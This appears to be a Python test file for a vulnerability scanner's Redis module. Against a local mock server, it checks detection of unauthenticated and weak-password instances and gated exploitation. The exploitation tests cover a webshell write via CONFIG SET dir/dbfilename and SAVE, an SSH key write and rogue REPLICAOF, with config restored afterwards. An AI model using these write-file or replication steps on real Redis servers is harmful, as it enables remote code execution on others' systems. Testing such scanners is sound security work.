"""Redis 服务检测/利用模块测试。

使用本地 asyncio 最小 RESP2 服务端（127.0.0.1 随机端口）验证：
  - RESP 编解码与 INFO 解析
  - 未授权访问检测（只读采集 / 去重 / 关闭端口无异常）
  - NOAUTH 实例弱口令检测
  - 写文件利用（webshell / ssh_key / replica）与 CONFIG 恢复
  - 利用门控：未设置 RAYSCAN_ENABLE_EXPLOIT=1 时不执行写操作
  - ServiceDetectionStage 将服务模块结果并入 ctx.raw_vulns
"""

import asyncio
from types import SimpleNamespace

from wvs.config import ConfigManager
from wvs.models import ScanTarget, Severity, VulnerabilityType
from wvs.modules.redis import RedisDetector
from wvs.modules.redis.exploit import RedisExploiter
from wvs.modules.redis.protocol import (
    RedisErrorReply,
    encode_command,
    parse_info,
    read_reply,
)


class MockRedisServer:
    """最小 RESP2 测试服务端（仅覆盖本模块会用到的命令）。"""

    def __init__(self, require_password=None, config_dir="/var/lib/redis", dbfilename="dump.rdb"):
        self.require_password = require_password
        self.config_dir = config_dir
        self.dbfilename = dbfilename
        self.replica_of = None
        self.commands = []
        self._server = None
        self.port = 0

    async def start(self):
        self._server = await asyncio.start_server(self._handle_client, "127.0.0.1", 0)
        self.port = self._server.sockets[0].getsockname()[1]
        return self

    async def stop(self):
        if self._server is not None:
            self._server.close()
            await self._server.wait_closed()
            self._server = None

    @staticmethod
    def _array_of_bulk(items):
        out = [b"*" + str(len(items)).encode() + b"\r\n"]
        for item in items:
            data = item.encode("utf-8") if isinstance(item, str) else item
            out.append(b"$" + str(len(data)).encode() + b"\r\n" + data + b"\r\n")
        return b"".join(out)

    @staticmethod
    async def _read_request(reader):
        line = await reader.readuntil(b"\r\n")
        if not line.startswith(b"*"):
            raise asyncio.IncompleteReadError(b"", 1)
        count = int(line[1:-2])
        args = []
        for _ in range(count):
            header = await reader.readuntil(b"\r\n")
            length = int(header[1:-2])
            data = await reader.readexactly(length)
            await reader.readexactly(2)
            args.append(data.decode("utf-8", errors="replace"))
        return args

    def _handle(self, args, authed):
        cmd = args[0].upper() if args else ""
        self.commands.append(list(args))
        if self.require_password is not None and not authed:
            if cmd == "AUTH":
                if len(args) >= 2 and args[1] == self.require_password:
                    return b"+OK\r\n", True
                return b"-WRONGPASS invalid username-password pair or user is disabled.\r\n", False
            return b"-NOAUTH Authentication required.\r\n", False

        if cmd == "PING":
            return b"+PONG\r\n", authed
        if cmd == "INFO":
            role = "slave" if self.replica_of else "master"
            info = (
                "# Server\r\n"
                "redis_version:7.2.4\r\n"
                "redis_mode:standalone\r\n"
                "os:Linux 5.15 x86_64\r\n"
                "arch_bits:64\r\n"
                "process_id:1234\r\n"
                "# Replication\r\n"
                f"role:{role}\r\n"
            )
            if self.replica_of:
                info += "master_link_status:down\r\n"
            return self._bulk(info), authed
        if cmd == "CONFIG" and len(args) >= 3 and args[1].upper() == "GET":
            name = args[2].lower()
            if name == "dir":
                return self._array_of_bulk(["dir", self.config_dir]), authed
            if name == "dbfilename":
                return self._array_of_bulk(["dbfilename", self.dbfilename]), authed
            return b"*0\r\n", authed
        if cmd == "CONFIG" and len(args) >= 4 and args[1].upper() == "SET":
            name = args[2].lower()
            if name == "dir":
                self.config_dir = args[3]
            elif name == "dbfilename":
                self.dbfilename = args[3]
            return b"+OK\r\n", authed
        if cmd == "DBSIZE":
            return b":3\r\n", authed
        if cmd == "SCAN":
            return b"*2\r\n$1\r\n0\r\n*2\r\n$3\r\nfoo\r\n$3\r\nbar\r\n", authed
        if cmd == "SET":
            return b"+OK\r\n", authed
        if cmd == "SAVE":
            return b"+OK\r\n", authed
        if cmd in ("REPLICAOF", "SLAVEOF") and len(args) >= 3:
            if args[1].upper() == "NO":
                self.replica_of = None
            else:
                self.replica_of = (args[1], args[2])
            return b"+OK\r\n", authed
        return b"-ERR unknown command\r\n", authed

    @staticmethod
    def _bulk(value):
        data = value.encode("utf-8")
        return b"$" + str(len(data)).encode() + b"\r\n" + data + b"\r\n"

    async def _handle_client(self, reader, writer):
        authed = self.require_password is None
        try:
            while True:
                try:
                    args = await self._read_request(reader)
                except (asyncio.IncompleteReadError, ConnectionError):
                    break
                reply, authed = self._handle(args, authed)
                writer.write(reply)
                await writer.drain()
        except Exception:  # noqa: BLE001
            pass
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:  # noqa: BLE001
                pass


def _config_for_port(port, **overrides):
    config = ConfigManager()
    config.set("modules.redis.ports", [port])
    config.set("modules.redis.connect_timeout", 2)
    config.set("modules.redis.command_timeout", 2)
    for key, value in overrides.items():
        config.set(key, value)
    return config


# ── 协议层 ──────────────────────────────────────────────────────


def test_encode_command_resp2_array():
    assert encode_command("SET", "k", "v") == b"*3\r\n$3\r\nSET\r\n$1\r\nk\r\n$1\r\nv\r\n"


def test_parse_info_skips_comments_and_malformed_lines():
    info = parse_info("# Server\r\nredis_version:7.2.4\r\nno-colon-line\r\n\r\nos:Linux\r\n")
    assert info == {"redis_version": "7.2.4", "os": "Linux"}


def test_read_reply_parses_nested_reply_types():
    async def scenario():
        reader = asyncio.StreamReader()
        reader.feed_data(b"*2\r\n$3\r\nfoo\r\n:7\r\n-ERR bad\r\n+PONG\r\n$-1\r\n")
        reader.feed_eof()
        return (
            await read_reply(reader),
            await read_reply(reader),
            await read_reply(reader),
            await read_reply(reader),
        )

    array_reply, error_reply, simple_reply, nil_reply = asyncio.run(scenario())
    assert array_reply == ["foo", 7]
    assert isinstance(error_reply, RedisErrorReply)
    assert error_reply.message == "ERR bad"
    assert simple_reply == "PONG"
    assert nil_reply is None


# ── 检测逻辑 ────────────────────────────────────────────────────


def test_detector_reports_unauthenticated_redis(monkeypatch):
    monkeypatch.delenv("RAYSCAN_ENABLE_EXPLOIT", raising=False)
    monkeypatch.delenv("RAYSCAN_REDIS_EXPLOIT_ACTION", raising=False)

    async def scenario():
        server = await MockRedisServer().start()
        try:
            module = RedisDetector(_config_for_port(server.port))
            first = await module.scan(ScanTarget(url="http://127.0.0.1"))
            second = await module.scan(ScanTarget(url="http://127.0.0.1"))
            return first, second
        finally:
            await server.stop()

    vulns, second = asyncio.run(scenario())
    assert len(vulns) == 1
    vuln = vulns[0]
    assert vuln.type == VulnerabilityType.UNAUTHORIZED_ACCESS
    assert vuln.severity == Severity.CRITICAL
    assert vuln.module == "redis"
    assert vuln.context["service"] == "redis"
    assert vuln.context["host"] == "127.0.0.1"
    assert vuln.context["redis_version"] == "7.2.4"
    assert vuln.context["config_dir"] == "/var/lib/redis"
    assert vuln.context["config_dbfilename"] == "dump.rdb"
    assert vuln.context["auth_required"] is False
    assert vuln.context["dbsize"] == 3
    assert vuln.context["sample_keys"] == ["foo", "bar"]
    assert "PONG" in vuln.evidence and "redis_version=7.2.4" in vuln.evidence
    # host 级去重：同一实例重复扫描不再发出请求/返回漏洞
    assert second == []


def test_detector_detects_weak_password(monkeypatch):
    monkeypatch.delenv("RAYSCAN_ENABLE_EXPLOIT", raising=False)
    monkeypatch.delenv("RAYSCAN_REDIS_EXPLOIT_ACTION", raising=False)

    async def scenario():
        server = await MockRedisServer(require_password="redis").start()
        try:
            module = RedisDetector(_config_for_port(server.port))
            return await module.scan(ScanTarget(url="http://127.0.0.1"))
        finally:
            await server.stop()

    vulns = asyncio.run(scenario())
    assert len(vulns) == 1
    vuln = vulns[0]
    assert vuln.type == VulnerabilityType.WEAK_CREDENTIALS
    assert vuln.severity == Severity.CRITICAL
    assert vuln.context["weak_password"] == "redis"
    assert vuln.context["auth_required"] is True
    assert vuln.context["redis_version"] == "7.2.4"
    assert "AUTH" in vuln.evidence


def test_detector_auth_required_without_weak_password_returns_empty(monkeypatch):
    monkeypatch.delenv("RAYSCAN_ENABLE_EXPLOIT", raising=False)
    monkeypatch.delenv("RAYSCAN_REDIS_EXPLOIT_ACTION", raising=False)

    async def scenario():
        server = await MockRedisServer(require_password="Zx9!strong-random-pass").start()
        try:
            module = RedisDetector(_config_for_port(server.port))
            return await module.scan(ScanTarget(url="http://127.0.0.1"))
        finally:
            await server.stop()

    assert asyncio.run(scenario()) == []


def test_detector_closed_port_returns_empty():
    async def scenario():
        server = await MockRedisServer().start()
        port = server.port
        await server.stop()
        module = RedisDetector(_config_for_port(port))
        return await module.scan(ScanTarget(url="http://127.0.0.1"))

    assert asyncio.run(scenario()) == []


def test_detector_does_not_run_write_exploit_without_env_gate(monkeypatch):
    monkeypatch.delenv("RAYSCAN_ENABLE_EXPLOIT", raising=False)
    monkeypatch.delenv("RAYSCAN_REDIS_EXPLOIT_ACTION", raising=False)

    async def scenario():
        server = await MockRedisServer().start()
        try:
            config = _config_for_port(server.port)
            config.set("modules.redis.exploit.enabled", True)
            config.set("modules.redis.exploit.action", "webshell")
            config.set("modules.redis.exploit.webshell_dir", "/var/www/html")
            module = RedisDetector(config)
            vulns = await module.scan(ScanTarget(url="http://127.0.0.1"))
            return vulns, list(server.commands)
        finally:
            await server.stop()

    vulns, commands = asyncio.run(scenario())
    assert len(vulns) == 1
    assert not any(
        len(cmd) >= 2 and cmd[0].upper() == "CONFIG" and cmd[1].upper() == "SET" for cmd in commands
    )


def test_detector_executes_webshell_exploit_when_gate_enabled(monkeypatch):
    monkeypatch.setenv("RAYSCAN_ENABLE_EXPLOIT", "1")
    monkeypatch.delenv("RAYSCAN_REDIS_EXPLOIT_ACTION", raising=False)

    async def scenario():
        server = await MockRedisServer().start()
        try:
            config = _config_for_port(server.port)
            config.set("modules.redis.exploit.enabled", True)
            config.set("modules.redis.exploit.action", "webshell")
            config.set("modules.redis.exploit.webshell_dir", "/var/www/html")
            module = RedisDetector(config)
            vulns = await module.scan(ScanTarget(url="http://127.0.0.1"))
            return vulns, list(server.commands)
        finally:
            await server.stop()

    vulns, commands = asyncio.run(scenario())
    assert len(vulns) == 2
    exploit_vuln = vulns[1]
    assert exploit_vuln.type == VulnerabilityType.REMOTE_CODE_EXECUTION
    assert exploit_vuln.context["exploit_action"] == "webshell"
    assert exploit_vuln.context["exploit_details"]["target_path"] == "/var/www/html/rayscan_poc.php"
    assert vulns[0].context.get("exploit_success") is True
    assert any(cmd[:1] == ["SAVE"] for cmd in commands)


def test_detector_read_action_merges_readonly_evidence(monkeypatch):
    monkeypatch.delenv("RAYSCAN_ENABLE_EXPLOIT", raising=False)
    monkeypatch.delenv("RAYSCAN_REDIS_EXPLOIT_ACTION", raising=False)

    async def scenario():
        server = await MockRedisServer().start()
        try:
            config = _config_for_port(server.port)
            config.set("modules.redis.exploit.enabled", True)
            config.set("modules.redis.exploit.action", "read")
            module = RedisDetector(config)
            return await module.scan(ScanTarget(url="http://127.0.0.1"))
        finally:
            await server.stop()

    vulns = asyncio.run(scenario())
    assert len(vulns) == 1
    assert vulns[0].context["exploit_read"]["redis_version"] == "7.2.4"
    assert "利用验证" in vulns[0].evidence


# ── 利用实现 ────────────────────────────────────────────────────


def test_exploit_webshell_writes_file_and_restores_config():
    async def scenario():
        server = await MockRedisServer().start()
        try:
            exploiter = RedisExploiter("127.0.0.1", server.port, timeout=2)
            outcome = await exploiter.execute("webshell", {"webshell_dir": "/var/www/html"})
            return outcome, list(server.commands), server.config_dir, server.dbfilename
        finally:
            await server.stop()

    outcome, commands, final_dir, final_dbfilename = asyncio.run(scenario())
    assert outcome.success is True
    assert outcome.details["target_path"] == "/var/www/html/rayscan_poc.php"
    flat = [" ".join(cmd) for cmd in commands]
    assert "CONFIG SET dir /var/www/html" in flat
    assert "CONFIG SET dbfilename rayscan_poc.php" in flat
    assert any(line.startswith("SET rayscan_poc ") for line in flat)
    assert "SAVE" in flat
    assert outcome.details["restored_config"] == {"dir": True, "dbfilename": True}
    assert final_dir == "/var/lib/redis"
    assert final_dbfilename == "dump.rdb"


def test_exploit_webshell_requires_directory():
    async def scenario():
        server = await MockRedisServer().start()
        try:
            exploiter = RedisExploiter("127.0.0.1", server.port, timeout=2)
            outcome = await exploiter.execute("webshell", {})
            return outcome, list(server.commands)
        finally:
            await server.stop()

    outcome, commands = asyncio.run(scenario())
    assert outcome.success is False
    assert "webshell_dir" in outcome.summary
    assert commands == []


def test_exploit_ssh_key_requires_public_key():
    async def scenario():
        server = await MockRedisServer().start()
        try:
            exploiter = RedisExploiter("127.0.0.1", server.port, timeout=2)
            return await exploiter.execute("ssh_key", {})
        finally:
            await server.stop()

    outcome = asyncio.run(scenario())
    assert outcome.success is False
    assert "ssh_public_key" in outcome.summary


def test_exploit_replica_sets_and_restores_replication():
    async def scenario():
        server = await MockRedisServer().start()
        try:
            exploiter = RedisExploiter("127.0.0.1", server.port, timeout=1)
            outcome = await exploiter.execute(
                "replica", {"replica_host": "10.0.0.9", "replica_port": 21000}
            )
            return outcome, list(server.commands), server.replica_of
        finally:
            await server.stop()

    outcome, commands, replica_of = asyncio.run(scenario())
    assert outcome.success is True
    assert outcome.details["replica_host"] == "10.0.0.9"
    assert outcome.details["restored"] is True
    flat = [" ".join(cmd) for cmd in commands]
    assert "REPLICAOF 10.0.0.9 21000" in flat
    assert "REPLICAOF NO ONE" in flat
    assert replica_of is None


def test_exploit_unknown_action_fails():
    async def scenario():
        server = await MockRedisServer().start()
        try:
            exploiter = RedisExploiter("127.0.0.1", server.port, timeout=2)
            return await exploiter.execute("drop_database", {})
        finally:
            await server.stop()

    outcome = asyncio.run(scenario())
    assert outcome.success is False
    assert "unsupported" in outcome.summary


# ── 集成：注册表 / ServiceDetectionStage / 仅服务模块跳过爬取 ──


def test_redis_module_registered_in_factory():
    from wvs.modules import register_all_modules
    from wvs.modules.base import ModuleFactory

    register_all_modules()
    assert "redis" in ModuleFactory.list_modules()
    info = ModuleFactory.get_module_info("redis")
    assert info.name == "redis"
    assert info.category == "lite"


def test_service_detection_stage_adds_vulns(monkeypatch):
    from wvs.core.orchestrator import ScanContext
    from wvs.core.stages import ServiceDetectionStage

    monkeypatch.delenv("RAYSCAN_ENABLE_EXPLOIT", raising=False)
    monkeypatch.delenv("RAYSCAN_REDIS_EXPLOIT_ACTION", raising=False)

    async def scenario():
        server = await MockRedisServer().start()
        try:
            config = _config_for_port(server.port)
            module = RedisDetector(config)
            fake_scanner = SimpleNamespace(config=config, session=None, _modules={"redis": module})
            ctx = ScanContext(fake_scanner)
            ctx.target = ScanTarget(url="http://127.0.0.1")
            await ServiceDetectionStage(fake_scanner).run(ctx)
            return ctx.raw_vulns, ctx.stage_failures
        finally:
            await server.stop()

    raw_vulns, stage_failures = asyncio.run(scenario())
    assert len(raw_vulns) == 1
    assert raw_vulns[0].type == VulnerabilityType.UNAUTHORIZED_ACCESS
    assert stage_failures == []


def test_only_service_modules_helper():
    from wvs.core.scanner import WAVScanner

    scanner = WAVScanner.__new__(WAVScanner)
    scanner._modules = {"redis": SimpleNamespace(service_only=True)}
    assert scanner._only_service_modules() is True

    scanner._modules = {"redis": SimpleNamespace(service_only=True), "sqli": SimpleNamespace()}
    assert scanner._only_service_modules() is False

    scanner._modules = {}
    assert scanner._only_service_modules() is False
